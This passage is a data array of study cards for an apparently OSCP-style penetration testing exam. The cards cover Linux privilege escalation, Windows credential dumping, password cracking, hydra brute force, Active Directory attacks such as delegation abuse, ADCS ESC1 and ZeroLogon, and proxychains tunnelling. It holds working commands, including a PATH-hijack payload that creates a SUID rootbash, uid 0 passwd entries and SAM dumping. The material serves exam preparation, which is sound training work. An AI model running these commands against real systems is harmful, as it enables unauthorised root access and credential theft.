    look: "A root process that does not show in the crontab you can read: wildcard tar, a backup script, a path you can hijack. Let it sit for two minutes, not twenty. A finding is UID=0 running a script you can write, or tar with a bare star in a directory you can write. Only cron.daily and systemd after two minutes is noise. Kill it. Do not leave pspy for twenty minutes.",
    cmd: `./pspy64`,
    alive: `CMD: UID=0  tar czf /tmp/backup.tar * 
# in a directory you can write
# or
CMD: UID=0  /opt/scripts/run.sh
# That output is the finding. A root command you can hijack. ls -la the script, or plant the checkpoint, then wait one cycle.`,
    dead: "Only cron.daily logs and systemd. Nothing new after two minutes. Kill it. That is not a finding. Nothing new after two minutes. Kill pspy. Do not plant files in /tmp and hope.",
    next: "If you saw a script, ls -la it. If you saw tar *, plant the checkpoint file you practised. Then wait one cycle only.",
  },
  {
    id: "lin-path",
    section: "Linux",
    title: "PATH hijack",
    look: "A root cron or a sudo NOPASSWD script that calls a command by name (cp, tar, service) and your user can write a directory that appears first in that PATH. A finding is the root job running your planted name and a SUID rootbash. A script that calls /usr/bin/cp with a full path, when you cannot edit the script, is noise. PATH does not matter. Do not plant cp in /tmp unless that directory is first in the job's PATH.",
    cmd: `echo $PATH
# inside the script, look for commands without a leading /
# plant
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > /tmp/cp
chmod +x /tmp/cp
# only if the job's PATH starts with /tmp, or you can change the script`,
    alive: "The root job runs /tmp/cp or your planted name, and /tmp/rootbash is SUID. That output is the finding. /tmp/rootbash is SUID. Run it with -p.",
    dead: "The script uses /usr/bin/cp with a full path, and you cannot edit the script. PATH is irrelevant. That is not a finding. Full paths and you cannot edit the script. Stop the PATH idea.",
    next: "/tmp/rootbash -p and you are root. -p keeps the privilege.",
  },
  {
    id: "lin-passwd",
    section: "Linux",
    title: "Writable passwd",
    look: "You can write /etc/passwd. Rare, obvious, and faster than a kernel bug. A finding is a new uid 0 line and su that gives euid 0. -rw-r--r-- root root is noise. You cannot write it. Do not keep staring. Screenshot before you rely on the extra user as your only note.",
    cmd: `ls -la /etc/passwd
# if you are the owner or it is world-writable
openssl passwd -1 -salt x pass123
# append a root-equivalent line using that hash
# user:hash:0:0:root:/root:/bin/bash
ls -la /etc/passwd`,
    alive: "The new line is in the file and su - user with that password gives euid 0. That output is the finding. su lands as root. Read proof.txt.",
    dead: "-rw-r--r-- root root. You cannot write it. Do not keep staring at it. That is not a finding. You cannot write passwd. Move on.",
    next: "Read proof.txt. Do not leave an extra root user as your only note. Screenshot first.",
  },
  {
    id: "lin-nfs2",
    section: "Linux",
    title: "NFS no_root_squash",
    look: "/etc/exports or showmount shows a share with no_root_squash. From Kali as root, files you create on the mount are root-owned on the server. A finding is no_root_squash and a SUID bash on the server. root_squash or all_squash is noise for the SUID idea. Your files are nobody. You can still read the share. Do that, then stop the SUID plan.",
    cmd: `showmount -e <ip>
cat /etc/exports
sudo mount -t nfs <ip>:/share /mnt/nfs
# on Kali, as root, if the share is no_root_squash
cp /bin/bash /mnt/nfs/rootbash
chmod +s /mnt/nfs/rootbash`,
    alive: "exports contains no_root_squash and the SUID bash appears on the server. That output is the finding. The exports line and the SUID bash. On the server, run it with -p.",
    dead: "root_squash or all_squash. Your files are nobody. Mounting the share still lets you read it. Do that, then stop the SUID idea. That is not a finding. Squash is on. Read the files. Do not plant a SUID bash.",
    next: "On the server, /share/rootbash -p.",
  },
  {
    id: "lin-listen",
    section: "Linux",
    title: "Local listeners",
    look: "A service bound to 127.0.0.1 that your nmap from Kali never saw. MySQL, a debug port, a dev admin panel. A finding is 127.0.0.1 with a port Kali never scanned, such as 3306, 8080, or 5005. Only 0.0.0.0 ports you already know, plus sshd, is noise. curl 127.0.0.1 from this shell. Do not point proxychains at 127.0.0.1. That address is Kali.",
    cmd: `ss -tlnp || netstat -tlnp
curl -sI http://127.0.0.1:<port>/`,
    alive: `127.0.0.1:3306
127.0.0.1:8080
127.0.0.1:5005
# That output is the finding. A localhost port. Talk to it from this shell, or forward it. Do not nmap it from Kali and expect to see it.`,
    dead: "Only 0.0.0.0 ports you already scanned, plus sshd. That is not a finding. Nothing is bound only to localhost. Do not build a tunnel for ports you already scanned.",
    next: "From this shell, curl 127.0.0.1 is enough. If the tool you need is on Kali, use the tunnel builder's victim loopback. Do not point proxychains at 127.0.0.1. That address is Kali.",
  },
  {
    id: "lin-jdebug",
    section: "Linux",
    title: "Java debug as root",
    look: "A Java process running as root and a JDWP port, often 5005, sometimes only on localhost. Confirm the user before you spend time on a debugger. A finding is a JVM owned by root with 5005 listening. Java as the app user you already are, or no debug port, is noise. The process list is not a vulnerability. One JDWP shot to run id. If it is not root, you only got another shell as yourself.",
    cmd: `ps aux | grep -i java
ss -tlnp | grep 5005`,
    alive: "root owns the JVM and 5005 is listening. That output is the finding. root and a debug port. One practised JDWP command that prints id.",
    dead: "Java is running as the app user you already are, or there is no debug port. The process list is not a vulnerability. That is not a finding. Java is you, or 5005 is closed. Do not attach a debugger.",
    next: "Use the JDWP approach you practised, one shot, to run id. If it is not root, you only got another shell as yourself.",
  },
  {
    id: "win-token",
    section: "Windows",
    title: "Groups are not a shell",
    look: "whoami /groups. NT AUTHORITY\\SERVICE is not SYSTEM. High Mandatory Level is not Administrators. A filtered Administrators token means you are in the group but UAC stripped it. A finding is Administrators with the group enabled, or High integrity together with Administrators. NT AUTHORITY\\SERVICE, Users, and a filtered Administrators token are noise. Filtered means UAC stripped it. SERVICE with SeImpersonate is Potatoes, not an admin shell.",
    cmd: `whoami /groups
whoami /priv`,
    alive: `BUILTIN\\Administrators  Alias  Enabled
# or
Mandatory Label\\High Mandatory Level
AND
BUILTIN\\Administrators
# That output is the finding. Enabled Administrators. You still need a privileged action. You are not already SYSTEM.`,
    dead: `NT AUTHORITY\\SERVICE
BUILTIN\\Users
# Administrators missing entirely
# Medium Mandatory Level plus Administrators in the group but the flag says filtered
# That is not a finding. SERVICE, Users, or a filtered token. Do not call it an admin shell.`,
    next: "Enabled Administrators: you still need a privileged action, you are not already SYSTEM. Filtered token: UAC bypass only if you practised one and the OS matches. SERVICE with SeImpersonate: Potatoes, not 'I am admin'.",
  },
  {
    id: "win-backup",
    section: "Windows",
    title: "SeBackupPrivilege",
    look: "The privilege is listed and Enabled. You can read files the ACL would otherwise deny, including a copy of the SAM. Disabled in the table means you do not have it. A finding is SeBackupPrivilege Enabled and secretsdump printing local NTLM hashes. The name absent, or Disabled, is noise. Do not hunt diskshadow. Pass the Administrator hash. Crack it only if you need the cleartext.",
    cmd: `whoami /priv | findstr /i backup
reg save hklm\\sam C:\\Users\\Public\\sam
reg save hklm\\system C:\\Users\\Public\\system
# copy both files to Kali
impacket-secretsdump -sam sam -system system LOCAL`,
    alive: "Enabled and secretsdump prints local NTLM hashes. That output is the finding. Enabled, and hashes. Pass the Administrator hash.",
    dead: "The name is absent, or it says Disabled. Do not hunt diskshadow. That is not a finding. The privilege is missing or Disabled. Stop. Do not invent a backup tool chain.",
    next: "The Administrator hash is pass-the-hash, not a crack, unless you need the cleartext.",
  },
  {
    id: "win-arch",
    section: "Windows",
    title: "Architecture before tools",
    look: "systeminfo says x64-based PC. A 32-bit mimikatz on a 64-bit Server 2022 fails even when you are Administrator. The error is not 'this host has no hashes'. A finding is x64-based PC and file saying PE32+. PE32 on an x64 box is noise. Access denied or a useless process is expected. Get the x64 build. Same rule for every Potato and PrintSpoofer. Check file and dir before you debug the exploit.",
    cmd: `systeminfo | findstr /C:"System Type"
echo %PROCESSOR_ARCHITECTURE%
# on Kali, before upload
file mimikatz.exe`,
    alive: "System Type: x64-based PC and file says PE32+ (x86-64). That output is the finding. The exe matches the OS. Then run it once.",
    dead: "file says PE32 (80386) and the box is x64. Access denied or a useless process is expected. Get the x64 build. That is not a finding. 32-bit tool on a 64-bit host. Do not debug the exploit.",
    next: "Same rule for every Potato and PrintSpoofer. Check file and dir before you debug the exploit.",
  },
  {
    id: "win-powerup",
    section: "Windows",
    title: "PowerUp, then confirm",
    look: "One pass to suggest service and unquoted issues. Every hit gets the manual card. PowerUp is not the proof. A finding is one service where you can also show SERVICE_CHANGE_CONFIG or a writable unquoted directory with icacls. A list of checks with no abuse function, or Access is denied when you run the manual command, is noise. PowerUp is not the proof.",
    cmd: `powershell -ep bypass -c ". .\\PowerUp.ps1; Invoke-AllChecks"
sc qc <svc>
icacls "<path>"`,
    alive: "It names one service where you can also show SERVICE_CHANGE_CONFIG or a writable unquoted directory with icacls. That output is the finding. One service the manual card confirms. One service, then stop.",
    dead: "A list of checks with no abuse function, or an abuse function that returns Access is denied when you run the manual command. That is not a finding. The abuse function is denied by hand. Do not trust the script.",
    next: "Run the matching Windows card by hand. One service. Then stop.",
  },
  {
    id: "win-history",
    section: "Windows",
    title: "PowerShell history",
    look: "The next user's password is often sitting in the history of the user you just landed as. This is a cred find, not a privilege bug. A finding is a net use, a runas, or a ConvertTo-SecureString line with a real password. A missing file, or a file that is only cd and dir, is noise. Check unattend and web.config next. Do not search a second history path for an hour.",
    cmd: `type %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt
type C:\\Users\\<you>\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt`,
    alive: "A net use, a runas, or a ConvertTo-SecureString line with a real password. That output is the finding. A password. Try it for every local user and for the domain.",
    dead: "The file does not exist, or it is only cd and dir. Check Unattend and web.config next, not a second history path for an hour. That is not a finding. No history, or only directory changes. Move to unattend. Do not grep the disk for history.",
    next: "Try that password for every local user and for the domain.",
  },
  {
    id: "win-transcript",
    section: "Windows",
    title: "PowerShell transcripts",
    look: "A transcript is a copy of a whole session, not the short history file. Admins leave them in Documents, on a share, or in a folder named Transcripts. The password in the file is the next login. A finding is a username and a password that is not the account you already are. No transcript files, or transcripts that are only whoami, is noise. The history card is the other file. Do not search the whole disk twice.",
    cmd: `dir /s /b C:\\Users\\*Transcript* C:\\Transcripts C:\\Users\\Public\\*.txt 2>nul
findstr /s /i /c:"password" /c:"ConvertTo-SecureString" /c:"net use" C:\\Transcripts\\*.txt C:\\Users\\Public\\Documents\\*.txt 2>nul`,
    alive: "A line with a username and a password that is not the account you already are. That output is the finding. A different user's password. On a domain, try that user on the DC before any exploit.",
    dead: "No transcript files, or they are only whoami and hostname. The history card is the other file. Do not search the whole disk twice. That is not a finding. No transcripts, or nothing but whoami. Stop the search.",
    next: "The password card. On a domain, that user is tried on the DC before any exploit.",
  },
  {
    id: "pw-keepass",
    section: "Passwords",
    title: "KeePass",
    look: "A .kdbx on a share, a home directory, or a mailbox you can already read. The file is not the password. The master password is a note beside it, or a password you already hold. Rockyou is the second try. A finding is a master password from john and a database entry you did not have. No password hashes loaded means the file is not a database. That is noise. Exhausted means the master password is not in the list. Do not download a second cracker. Rockyou is the second try, after passwords you already hold.",
    cmd: `keepass2john loot.kdbx > keepass.hash
# passwords you already have, once
john --wordlist=candidates.txt keepass.hash
john --wordlist=/usr/share/wordlists/rockyou.txt keepass.hash
john --show keepass.hash`,
    alive: "john prints the master password, and the database lists a user you did not have. That output is the finding. The master password and a new entry. Each entry is the password card again.",
    dead: "No password hashes loaded means the file is not a database. Exhausted means the master password is not in the list. Do not download a second cracker. That is not a finding. The file is not a kdbx, or the lists are exhausted. Stop. Do not switch crackers.",
    next: "Each entry is the password card again. A domain admin entry is the DC, then DCSync.",
  },
  {
    id: "ad-nocreds",
    section: "Active Directory",
    title: "Before you have creds",
    look: "Standalones, or the minute before you type the exam password. Null shares, anonymous LDAP, and a user list. No passwords yet, so no spray. A finding is a readable share, a naming context, or real users from a RID cycle. Access denied on all three is noise. Wait for the exam user. Do not kerbrute a giant name list yet. The first password is still the one the exam gave you.",
    cmd: `nxc smb <ip> -u '' -p '' --shares
ldapsearch -x -H ldap://<ip> -s base namingContexts
lookupsid.py <domain>/<ip> -no-pass | head`,
    alive: "A readable share, a naming context, or a RID cycle that prints real users. That output is the finding. Users or a share. Save the names. Do not spray.",
    dead: "Access denied on all three. Wait until you have the exam user. Do not kerbrute a giant name list yet. That is not a finding. Access denied on null SMB, anonymous LDAP, and the RID cycle. Stop. Do not brute names.",
    next: "If you got users, save them. The first password is still the one the exam gave you.",
  },
  {
    id: "ad-bh",
    section: "Active Directory",
    title: "Reading BloodHound",
    look: "Shortest path from your owned user to Domain Admins or to a computer you can admin. You are not collecting the domain to admire it. A finding is a path of one to three edges you recognise. No path, and a second collection, is noise. The graph will not change. Local privesc on a domain-joined host is the missing edge. Do the first edge only. Do not pre-plan six hops.",
    cmd: `bloodhound-python -u <user> -p '<pass>' -d <domain> -ns <dc> -c All --zip
# import once
# queries:
# shortest path to Domain Admins from owned
# shortest path to high value targets`,
    alive: "A path of one to three edges you recognise: MemberOf, GenericAll, ForceChangePassword, HasSession, CanRDP, SQLAdmin. That output is the finding. One short path. Do the first edge, mark owned, then re-query.",
    dead: "No path, and you collect a second time hoping the graph changes. It will not. Local privesc on a domain-joined host is the missing edge. That is not a finding. No path. Do not collect again. Look at the local host.",
    next: "Do the first edge only. Mark the principal owned after it works. Then re-query. Do not pre-plan six hops.",
  },
  {
    id: "ad-acl",
    section: "Active Directory",
    title: "The ACL you can actually use",
    look: "An edge on your user. GenericAll or ForceChangePassword on a user. GenericAll or AddMember on a group. GenericWrite is a shadow-credential or an SPN, not 'edit the description and stop'. A finding is a password change that sticks, or your user appearing in the group. Access is denied means you mis-read the edge. That is noise. Do not reset a random user. GenericWrite is a shadow credential or an SPN, not an edited description you then abandon.",
    cmd: `# force a password you choose, only when the edge says you can
net rpc password <targetuser> 'NewPass!23' -U <domain>/<you>%'<pass>' -S <dc>
# or bloodyAD, if that is what you practised
# group
net group "<target group>" <you> /add /domain`,
    alive: "The password change sticks and nxc shows [+] for that user, or your user appears in the group. That output is the finding. [+] for the new password, or you are in the group. Enumerate as that user, or take the host the group admins.",
    dead: "Access is denied. You mis-read the edge. Go back to the graph. Do not reset a random user. That is not a finding. Access is denied. Re-read the edge. Do not reset another account.",
    next: "The new user gets the enum and roast cards again. If the group was admins on one host, that host is next.",
  },
  {
    id: "ad-deleg",
    section: "Active Directory",
    title: "Delegation",
    look: "Identify: find-delegation lists a principal you already control, and a target SPN. Unconstrained on a domain controller, with no coerce, is not this path. A finding is your account on a target SPN and a SYSTEM shell on that one host. Nothing, or only unconstrained on a DC you cannot abuse without coercion, is noise. Coercion and relay are not the exam plan. One target.",
    cmd: `# 1. Identify
nxc ldap <dc> -u <user> -p '<pass>' -M find-delegation
# 2. Constrained, from an account you own, to the SPN it printed
impacket-getST <domain>/<you>:'<pass>' -spn <spn> -impersonate Administrator -dc-ip <dc>
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass <domain>/Administrator@<target>`,
    alive: `find-delegation prints your account and a SPN
psexec opens a shell
whoami is nt authority\\system on that one host
# That output is the finding. The SPN is yours to impersonate and psexec is SYSTEM on that host.`,
    dead: "Nothing, or only domain controllers with the normal unconstrained setting you cannot abuse without coercion. Coercion and relay are not your exam plan. That is not a finding. No usable delegation, or it needs coercion. Stop. Do not relay.",
    next: "Constrained from a user you own: the getST impersonation you practised, then pass that ticket to the listed host. One target.",
  },
  {
    id: "ad-laps",
    section: "Active Directory",
    title: "LAPS",
    look: "Identify: the LAPS module prints a local Administrator password for one computer. That is admin of that host, not domain admin. A finding is (Pwn3d!) on that one computer with the LAPS password. The module printing nothing is noise. You cannot read LAPS. Do not query every OU. Local admin of one host is not domain admin until something else says so.",
    cmd: `# 1. Identify
nxc ldap <dc> -u <user> -p '<pass>' -M laps
# 2. Use that password on that one computer
nxc smb <computer> -u Administrator -p '<laps-pass>'
nxc winrm <computer> -u Administrator -p '<laps-pass>'
evil-winrm -i <computer> -u Administrator -p '<laps-pass>'
whoami`,
    alive: `(Pwn3d!) on that computer
whoami is administrator
# That output is the finding. Administrator on that computer. Landing checks. It may still not be domain admin.`,
    dead: "Module prints nothing. You cannot read LAPS. Do not keep querying every OU. That is not a finding. No LAPS password. Stop querying.",
    next: "WinRM or SMB to that one computer with the local admin. Landing checks. It may still not be domain admin.",
  },
  {
    id: "ad-gpp",
    section: "Active Directory",
    title: "GPP passwords in SYSVOL",
    look: "Identify: Groups.xml or a scheduled-task xml in SYSVOL contains cpassword. No cpassword means this path is dead. A finding is a clear password from cpassword and [+] for that user. No xml, or xml with no cpassword, is noise. SYSVOL can still hold a hard-coded password. Skim once, then leave. The decrypted password is one spray, not rockyou.",
    cmd: `# 1. Identify
nxc smb <dc> -u <user> -p '<pass>' -M gpp_password
# 2. If the module prints the ciphertext and not the password
gpp-decrypt '<cpassword>'
# 3. One login with the clear password
nxc smb <dc> -u <user-from-xml> -p '<clear>'`,
    alive: `gpp-decrypt prints a clear password
nxc prints [+] for that user
# That output is the finding. A clear password and [+]. One spray against users you have.`,
    dead: "No xml, or xml with no cpassword. SYSVOL is not empty of scripts: still skim for a hard-coded password, then leave. That is not a finding. No cpassword. One skim of scripts, then leave SYSVOL.",
    next: "The decrypted password is sprayed once, against users you have, not against rockyou.",
  },
  {
    id: "ad-shares",
    section: "Active Directory",
    title: "Domain shares",
    look: "Scripts, xml, ps1, config, and IT notes. Not a place to download every ISO. A finding is READ on a non-default share and a file that contains a password or a username. SYSVOL and NETLOGON only, after the GPP check, is noise. IPC$ is not a file share. Do not download ISOs.",
    cmd: `nxc smb <cidr> -u <user> -p '<pass>' --shares
nxc smb <ip> -u <user> -p '<pass>' --spider 'Scripts' --pattern 'pass|kdbx|xml|config'`,
    alive: "READ on a non-default share and a file that contains a password or a username. That output is the finding. A secret in a script or config. Put it in nxc before you spider the next host.",
    dead: "SYSVOL and NETLOGON only, and you already did the GPP check. IPC$ is not a file share. That is not a finding. Only the default shares, and GPP is already done. Do not spider the subnet.",
    next: "The new cred goes into nxc before you spider a second host.",
  },
  {
    id: "ad-ptt",
    section: "Active Directory",
    title: "Pass the ticket",
    look: "You have a ccache or a kirbi, from a roast you already cracked or from a session on a host. The ticket is the credential. You do not need to crack it if it is already yours. A finding is (Pwn3d!) or a shell without typing a password. Clock skew, fixed once, is a retry, not a new bug. KDC_ERR_PREAUTH after the clock is fixed is noise. A ticket for a user with no admin rights will not psexec. That is not a broken ticket. Use a service ticket only on that SPN's host.",
    cmd: `export KRB5CCNAME=/home/kali/user.ccache
nxc smb <dc> -u <user> --use-kcache
impacket-psexec <domain>/<user>@<dc> -k -no-pass
sudo ntpdate -u <dc>
date -u`,
    alive: "(Pwn3d!) or a shell without you typing a password. That output is the finding. A shell from the ticket. Landing checks on that host.",
    dead: "Clock skew too great, or KDC_ERR_PREAUTH. Fix the clock with ntpdate or date -u against the DC, then try once more. A ticket for a user with no admin rights will not psexec. That is not a broken ticket. That is not a finding. The ticket has no admin rights, or the clock is still wrong after one fix. Do not forge a different ticket yet.",
    next: "If it is a service ticket for one SPN, use it on that host only.",
  },
  {
    id: "ad-adcs",
    section: "Active Directory",
    title: "ADCS, only if it is there",
    look: "Open this only after a domain username and password are already yours, and roast, ACL, and shares did not give you a path. You are checking whether a certificate authority exists. You are not working through ESC2 and the rest. A finding is ESC1 with Enrollee Supplies Subject, then an NT hash, then (Pwn3d!). No CA, or no vulnerable template, is noise. Do not open the next ESC number because this one was empty. One template, the one find marked.",
    cmd: `certipy find -u <user>@<domain> -p '<pass>' -dc-ip <dc> -vulnerable -stdout
# ESC1 only. CA name and template name come from that output.
certipy req -u <user>@<domain> -p '<pass>' -dc-ip <dc> -ca '<CA>' -template '<Template>' -upn administrator@<domain>
certipy auth -pfx administrator.pfx -dc-ip <dc>`,
    alive: `ESC1 and Enrollee Supplies Subject
certipy auth prints an NT hash
nxc smb <dc> -u administrator -H <hash> prints (Pwn3d!)
# That output is the finding. ESC1, a hash, and (Pwn3d!) as administrator. Pass the hash. Do not request a second template.`,
    dead: "No CA, or find prints no vulnerable template. Stop. Do not open the next ESC number because this one was empty. That is not a finding. No CA or no vulnerable template. Stop. Do not work ESC2.",
    next: "One template, the one find marked. auth prints an NT hash. Pass it with nxc. Do not request a second template.",
  },
  {
    id: "ad-zerologon",
    section: "Active Directory",
    title: "ZeroLogon is a last look",
    look: "An unpatched DC and every identity path above is dead. CVE-2020-1472 is not the opener. A patched 2022 DC will not fall over because you hoped. A finding is the module saying the DC is vulnerable, and only after roast, ACL, LAPS, shares, and local privesc are dead. Not vulnerable is noise. A patched DC will not fall because you hoped. If you do exploit it, dump hashes, restore the password if the tool requires it, and screenshot proof first.",
    cmd: `# only after roast, ACL, LAPS, shares, and local privesc are dead
nxc smb <dc> -u '' -p '' -M zerologon`,
    alive: "The module says the DC is vulnerable. Then one exploit you have already practised, knowing it can break the DC if you do it wrong. That output is the finding. Vulnerable, and every identity path is already dead. One practised exploit, knowing it can break the DC.",
    dead: "Not vulnerable. Stop. Go back to a standalone or a host you under-enumerated. That is not a finding. Not vulnerable. Stop. Go back to a host you under-enumerated.",
    next: "If you take the DC this way, dump hashes, set the password back if the tool requires it, and screenshot proof before you do anything else.",
  },
  {
    id: "pw-sshkey",
    section: "Passwords",
    title: "You cannot see a key passphrase",
    look: "An OpenSSH private key. BEGIN OPENSSH PRIVATE KEY looks the same with a passphrase and without one. The file will not say 'encrypted' in a way you should trust by eye. A finding is a passphrase prompt and then john printing the password. ssh connecting with no prompt means the key is not encrypted. That is a finding of a different kind: use the key, do not run john. No password hashes loaded means you pointed john at the raw key. That is noise.",
    cmd: `file id_key
ssh -i id_key user@<ip>
# if it asks for a passphrase
ssh2john id_key > key.hash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
john --show key.hash`,
    alive: `Enter passphrase for key
# then john prints
id_key:thepassword
# That output is the finding. A passphrase, then the cracked password, then ssh -i. The passphrase is for the key. Try it as a sudo password only after the login works.`,
    dead: "ssh connects with no prompt. The key has an empty passphrase. Do not run john. Or john says No password hashes loaded: you pointed it at the raw key instead of ssh2john output. That is not a finding. The key has no passphrase, so john is the wrong tool, or john saw no hash because you skipped ssh2john. Fix that. Do not stare at the armor.",
    next: "ssh -i id_key. The passphrase is for the key, not a sudo password, until you try it as one.",
  },
  {
    id: "pw-linuxhash",
    section: "Passwords",
    title: "Linux hashes",
    look: "The prefix picks the tool. $6$ is sha512crypt. $y$ is yescrypt and john is the easier cracker. You need both passwd and shadow for unshadow. A finding is user:password from --show. No password hashes loaded means you only copied passwd, which has an x. That is noise. Exhausted means not in rockyou. su, then sudo -l as that user. Try the password for root once.",
    cmd: `unshadow passwd shadow > u.txt
john --wordlist=/usr/share/wordlists/rockyou.txt u.txt
john --show u.txt`,
    alive: "user:password in --show. That output is the finding. A password. su to that user and read sudo -l.",
    dead: "No password hashes loaded: you only copied /etc/passwd, which has an x in the hash field. Or exhausted: not in rockyou. That is not a finding. You hashed the passwd file, or rockyou is exhausted. Stop.",
    next: "su user, then sudo -l as that user. Their password is often reused for root on a lab box. Try it once.",
  },
  {
    id: "pw-rule",
    section: "Passwords",
    title: "One rule, then stop",
    look: "Rockyou missed, and the password looks like a season plus a year or the company name. One rules pass. Not a four-hour mask. A finding is a human password cracked after one best64 pass. Exhausted again means the secret is random. Pass the hash if it is NTLM. If it is a TGS, the roast is a dead end. Do not start a four-hour mask.",
    cmd: `hashcat -m 1000 ntlm.txt -w 3 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 ntlm.txt --show`,
    alive: "Cracked after the rule, and the password is something a human set. That output is the finding. A password a person would set. Use it, then go back to enumeration.",
    dead: "Exhausted again. The secret is random. Pass the hash if it is NTLM. If it is a TGS, the roast is a dead end. That is not a finding. Exhausted after the rule. Stop cracking. Pass an NT hash or leave the TGS.",
    next: "Back to enumeration. Cracking is not the exam.",
  },
  {
    id: "pw-hydra",
    section: "Passwords",
    title: "Hydra only with a tiny list",
    look: "You have two or three passwords and a login form or SSH, and spray is the wrong tool. Hydra against rockyou on the exam is how you lock an account or waste an hour. A finding is a login and password hydra prints, and you found that password on the box, not in rockyou. A screen of failures is noise. Stop after the small list. A false positive means the failure string is wrong. Do not switch found.txt for rockyou.",
    cmd: `hydra -L users.txt -P found.txt ssh://<ip>
hydra -l admin -P found.txt <ip> http-post-form '/login:user=^USER^&pass=^PASS^:Invalid'`,
    alive: "[22][ssh] host: login: password succeeds, and you found the password on the box, not in rockyou. That output is the finding. One pair that logs in. Confirm it by hand.",
    dead: "A screen of failures. Stop after the small list. Fix the http-post-form failure string before you believe a false positive. That is not a finding. The small list failed, or every line succeeded because the failure string is wrong. Fix the string or stop. Do not use rockyou.",
    next: "Or open Builders and pick hydra. If the failure text is a guess, build the form from the browser. Do not switch found.txt for rockyou.",
  },
  {
    id: "pw-hydra-form",
    section: "Passwords",
    title: "Hydra — build the form",
    look: "The password list is the small file you already have. The part that goes wrong is the form string. One failed login in the browser tells you the path, the body, and the failure text. A huge __VIEWSTATE in the body means stop. That value expires and hydra will lie. A finding is hydra printing a pair you can log in with once in the browser. Every line a failure is noise. Every line a success means the failure string is wrong. That is also noise. Do not point -P at rockyou, and do not hydra SMB or RDP at a domain. A huge VIEWSTATE means stop.",
    cmd: `# browser: bad login, Network tab, the POST
# path, then body with ^USER^ and ^PASS^, then text that appears only on failure
hydra -l admin -P found.txt -t 1 -f <ip> http-post-form "/login.php:username=^USER^&password=^PASS^:Invalid Password!"
# port 443
hydra -l admin -P found.txt -t 1 -f <ip> https-post-form "/db/index.php:password=^PASS^&login=Log+In:Incorrect password"
# success text instead, when the failure text is useless. S= is the success marker.
hydra -l admin -P found.txt -t 1 -f <ip> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:S=Location"
# other services. -u tries every user with one password before the next password.
hydra -t 1 -f -u -L users.txt -P found.txt ssh://<ip>
hydra -t 1 -f -l <user> -P found.txt ftp://<ip>
hydra -t 1 -f -l administrator -P found.txt rdp://<ip>
hydra -t 1 -f -l <user> -P found.txt smb://<ip>`,
    alive: "Hydra prints the host, the login, and the password, and you can log in once with that pair in the browser. That output is the finding. A pair that works in the browser. Then SSH, SMB, or WinRM by hand. Hydra is finished.",
    dead: "Every line is a failure, or every line is a success. The second one means the failure string is wrong. Fix the string. Do not point -P at rockyou, and do not hydra SMB or RDP at a domain. That is not a finding. All failures, or all successes. Fix the marker or stop. Do not hydra a domain.",
    next: "One login. Confirm it. The same password goes to SSH, SMB, or WinRM by hand. Hydra is finished.",
  },
  {
    id: "pv-proxy",
    section: "Tunneling",
    title: "proxychains4.conf",
    look: "SOCKS from ssh -D or from Chisel R:socks. Ligolo does not read this file. The file is wrong, on a default Kali, because it skips 10/8, 172.16/12, and 192.168/16. Those are the exam networks. Traffic then goes direct and the tunnel looks dead. A finding is the three private localnet lines commented, and one socks5 line on the port ss shows, usually 1080. An uncommented localnet 10.0.0.0, a socks port of 9050 while Chisel opened 1080, or two uncommented proxy lines, is noise. The tunnel will look dead because traffic never enters it. Ligolo does not read this file.",
    cmd: `# what Kali is doing right now
grep -n -E 'localnet|strict_chain|dynamic_chain|proxy_dns|^socks' /etc/proxychains4.conf
# write the exam file. One proxy. DNS through it. Private ranges are NOT excluded.
sudo tee /etc/proxychains4.conf >/dev/null << 'EOF'
# one of these. not both.
# strict_chain  fails if this one proxy is down. use this.
# dynamic_chain skips a dead proxy. only useful if you listed more than one.
strict_chain
# random_chain is not an exam option.
proxy_dns
quiet_mode
tcp_read_time_out 15000
tcp_connect_time_out 8000
# localnet is the list of addresses that BYPASS the proxy.
# 127 is correct. 10, 172.16, and 192.168 must stay commented.
localnet 127.0.0.0/255.0.0.0
# localnet 10.0.0.0/255.0.0.0
# localnet 172.16.0.0/255.240.0.0
# localnet 192.168.0.0/255.255.0.0
[ProxyList]
# type  address      port
# must match the port you actually opened
socks5 127.0.0.1 1080
# socks4 127.0.0.1 1080
# http   127.0.0.1 8080
EOF
ss -tlnp | grep 1080`,
    alive: "The three private localnet lines start with #. The one socks5 line matches the port from ss -tlnp, usually 1080. That output is the finding. Private ranges are commented and the socks line matches the open port. Then use the next card.",
    dead: "localnet 10.0.0.0 is uncommented, or socks5 says 9050 while Chisel opened 1080. Or two proxy lines are both uncommented, so it tries to chain them. That is not a finding. The bypass lines are active or the port is wrong. Fix the file. Do not blame the internal host.",
    next: "The next card is which tools obey the file, and the nmap flags that do not lie.",
  },
  {
    id: "pv-px-use",
    section: "Tunneling",
    title: "What you run through it",
    look: "proxychains only hooks programs that connect with normal libc. A raw SYN scan never enters the file. A Go binary often ignores it too. If the tool does not use the proxy, use Ligolo or an ssh -L of that one port. A finding is curl headers from a host Kali cannot reach, and nmap -sT listing a few real ports. The same ports as a direct nmap means the localnet lines bypassed the proxy. Every port open means you used -sS. Both are noise. A Go binary that ignores libc will not use the file. A /24 is Ligolo.",
    cmd: `# confirm the SOCKS port is open before you blame the tool
ss -tlnp | grep 1080
# these obey the file
proxychains4 -q curl -sI http://172.16.0.10/
proxychains4 -q nmap -Pn -sT -n -p 22,80,445,3389,5985 172.16.0.10
proxychains4 -q smbclient -N -L //172.16.0.10/
proxychains4 -q nxc smb 172.16.0.10 -u <user> -p '<pass>'
# a browser, set in the browser, not wrapped
# manual proxy, SOCKS5, 127.0.0.1, 1080, and proxy DNS
# these do not obey it
# nmap -sS     raw sockets, every port looks open or filtered
# masscan
# a Go tool whose file says statically linked and is not using libc
# -f uses a copy, when you do not want to edit the system file
proxychains4 -f ~/exam/pc.conf -q curl -sI http://172.16.0.10/`,
    alive: "curl -sI through it returns headers from a host Kali cannot reach directly. nmap -sT lists a few real ports, not all 65535 open. That output is the finding. A real internal response through the proxy. Service cards, one host at a time.",
